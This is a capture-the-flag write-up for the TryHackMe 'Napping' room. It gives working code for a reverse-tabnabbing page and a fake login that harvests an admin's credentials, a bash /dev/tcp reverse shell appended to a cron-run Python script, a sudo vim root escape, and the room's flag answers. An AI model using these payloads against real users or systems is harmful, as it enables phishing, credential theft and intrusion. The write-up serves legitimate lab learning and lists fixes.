---
tags:
  - CTF
  - TryHackMe
  - writeup
  - credential-harvest
  - cron
  - gtfobins
  - linux
  - python
  - reverse-tabnabbing
  - sudo-vim
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{Wh@T_1S_Tab_NAbbiN6_&_PrinCIPl3_of_L3A$t_PriViL36E}
  user: THM{Wh@T_1S_Tab_NAbbiN6_&_PrinCIPl3_of_L3A$t_PriViL36E}
  root: THM{Adm1n$_jU$t_c@n'T_stAy_Aw@k3_T$k_tsk_tSK}
---

# Napping — TryHackMe

## Summary
A web app with a user-submitted link feature using `target="_blank"` without `rel="noopener noreferrer"`. This enables **reverse tabnabbing** — when an admin clicks a submitted link, the new tab can redirect the original tab to a phishing page we control, stealing admin credentials. Use those creds to SSH in, pivot to another user via a cron job running a Python script, then escalate via sudo vim.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{Wh@T_1S_Tab_NAbbiN6_&_PrinCIPl3_of_L3A$t_PriViL36E}` |
| Root flag | `THM{Adm1n$_jU$t_c@n'T_stAy_Aw@k3_T$k_tsk_tSK}` |

---

## Enumeration
```bash
nmap -sVC -T4 <IP>
# 22/SSH, 80/HTTP (Apache)

# Register a user account on the web app
# Browse to the link submission feature
# View page source → find <a href="..." target="_blank"> without rel="noopener"
# This is the reverse tabnabbing vector
```

---

## Step 1 — Reverse Tabnabbing: Steal Admin Credentials

### How it works

> [!note] Reverse Tabnabbing
> The attack is "reverse" because the **new** tab attacks the **original** tab, not the other way around. The fix is a single HTML attribute: `rel="noopener noreferrer"`.

When a link is opened with `target="_blank"` and no `rel="noopener"`, the new tab has access to `window.opener` — a reference to the original tab. The new tab can redirect the original tab to any URL, including a phishing page.

**Attack flow:**
1. Admin opens our submitted link in a new tab
2. Our page runs `window.opener.location = "http://<YOUR_IP>/fake-login.html"`
3. The original tab (the real site) is redirected to our fake login page
4. Admin thinks their session expired and logs in again
5. Credentials are captured on our listener

### Create the malicious page (served on our HTTP server)

```html
<!-- evil.html — served at http://<YOUR_IP>/evil.html -->
<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
<script>
// Redirect the opener (original tab) to our phishing page
if (window.opener) {
    window.opener.location = "http://<YOUR_IP>/fake-login.html";
}
</script>
<p>Please wait...</p>
</body>
</html>
```

### Create the phishing login page

```html
<!-- fake-login.html — clone of the real site's login page -->
<!DOCTYPE html>
<html>
<head><title>Login - Please authenticate</title></head>
<body>
<h2>Session Expired. Please Log In Again.</h2>
<form action="http://<YOUR_IP>/capture.php" method="POST">
    <input type="text" name="username" placeholder="Username"><br>
    <input type="password" name="password" placeholder="Password"><br>
    <button type="submit">Login</button>
</form>
</body>
</html>
```

### Capture credentials

```bash
# Serve files and capture POST
php -S 0.0.0.0:80
# Or use nc to catch the raw POST, or Python Flask

# Alternatively — just use nc and read the POST body
nc -lvnp 80
```

### Submit the link

Submit `http://<YOUR_IP>/evil.html` via the web app's link submission form. When the admin clicks it, their session tab gets hijacked and they enter credentials into our fake page.

Captured credentials: admin username + password (URL-encoded — decode before use).

---

## Step 2 — SSH Login → Lateral Movement

```bash
ssh <captured_username>@<IP>
# Password: <captured_password>

# Enumerate users
cat /etc/passwd | grep sh$
# Users: daniel (admin), adrian

# Note: user flag is in /home/adrian — need to pivot
```

### Find the cron-executed Python script

```bash
# Check for interesting files
ls /home/daniel/
# query.py  site_status.txt

cat query.py
# Python script that checks website status and writes to site_status.txt
# Runs as a cron job — check who owns it and if it's writeable

ls -la /home/daniel/query.py
# Writeable by daniel (current user)

# pspy confirms: cron runs query.py as adrian
```

> [!warning] Script Ownership vs Execution Context
> `query.py` is owned by daniel but the cron job runs it as adrian. A writeable script that executes as a different user is a lateral movement path regardless of file permissions. Always check cron execution context with `pspy`.

### Inject reverse shell into query.py

```bash
cat >> /home/daniel/query.py << 'EOF'
import os
os.system("bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'")
EOF
```

```bash
nc -lvnp 4444
# Wait for cron → shell as adrian

cat /home/adrian/user.txt
# THM{Wh@T_1S_Tab_NAbbiN6_&_PrinCIPl3_of_L3A$t_PriViL36E}
```

---

## Step 3 — Sudo vim → Root

> [!tip] Interactive Editors in Sudoers = Root Shells
> vim, nano, less, man, more -- any tool that can invoke a shell from within itself gives root when run with sudo. Check [GTFOBins](https://gtfobins.github.io/) for the escape syntax.

```bash
sudo -l
# (ALL) NOPASSWD: /usr/bin/vim

# GTFOBins vim escape
sudo vim -c ':!/bin/bash'

whoami
# root

cat /root/flag.txt
# THM{Adm1n$_jU$t_c@n'T_stAy_Aw@k3_T$k_tsk_tSK}
```

---

## Attack Chain Summary

```
Register account → submit link with target="_blank" (no noopener)
  → Host evil.html: window.opener.location → fake-login.html
  → Admin clicks link → original tab hijacked → phishing page
  → Admin re-enters credentials → captured on attacker server

  → SSH as daniel (admin) with captured creds
  → /home/daniel/query.py writeable → runs as adrian via cron
  → Inject reverse shell into query.py → shell as adrian → user flag

  → sudo -l: vim (NOPASSWD)
  → sudo vim -c ':!/bin/bash' → root → root flag
```

---

## Key Concepts

**Reverse Tabnabbing**
When a link opens with `target="_blank"` and no `rel="noopener"`, the new tab can access `window.opener` — a reference to the tab that opened it. `window.opener.location = "http://evil.com"` redirects the original tab to any URL. The attack is "reverse" because the new tab attacks the original, rather than the other way around.

**The fix:** `<a href="..." target="_blank" rel="noopener noreferrer">` — `noopener` nullifies the `window.opener` reference. Without it, any external link is a credential theft vector against authenticated users.

**Principle of least privilege — the cron context**
The script `query.py` ran with adrian's privileges even though daniel owned it. If the cron job or service account that runs the script doesn't need elevated privileges, it shouldn't have them. Daniel having write access to a script that runs as another user is a privilege escalation path by design.

**sudo vim (GTFOBins)**
`vim` with sudo can break out to a shell via `:!/bin/bash` in command mode. Any text editor with sudo is effectively a root shell — vim, nano, less, man, more. This is a well-known GTFOBins entry and should never appear in production sudoers.

---

## Tools

| Tool | Purpose |
|---|---|
| `php -S` or `nc` | Serve phishing pages and capture POST |
| `pspy` | Identify cron-executed scripts and their UID |
| `vim -c ':!/bin/bash'` | GTFOBins sudo escape |

---

## Lessons Learned

1. **`target="_blank"` without `rel="noopener"` is a phishing primitive.** Any site that allows users to submit links and renders them with `target="_blank"` is vulnerable to reverse tabnabbing against its authenticated users — including admins. The fix is a single HTML attribute.

2. **Script ownership ≠ script execution context.** A writeable script that runs as a different user under cron is a lateral movement path regardless of file permissions. Audit cron jobs for privilege mismatch between owner and executor.

3. **Interactive editors in sudoers are root shells.** vim, nano, less — any tool that can invoke a shell from within itself gives root access when run with sudo. Treat them the same as `/bin/bash` in sudoers.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `netcat` | Reverse shell listener / networking |
| `ssh` | Remote shell access |
| `pspy` | Process monitoring without root |

---

*TryHackMe — Napping | Pwned*
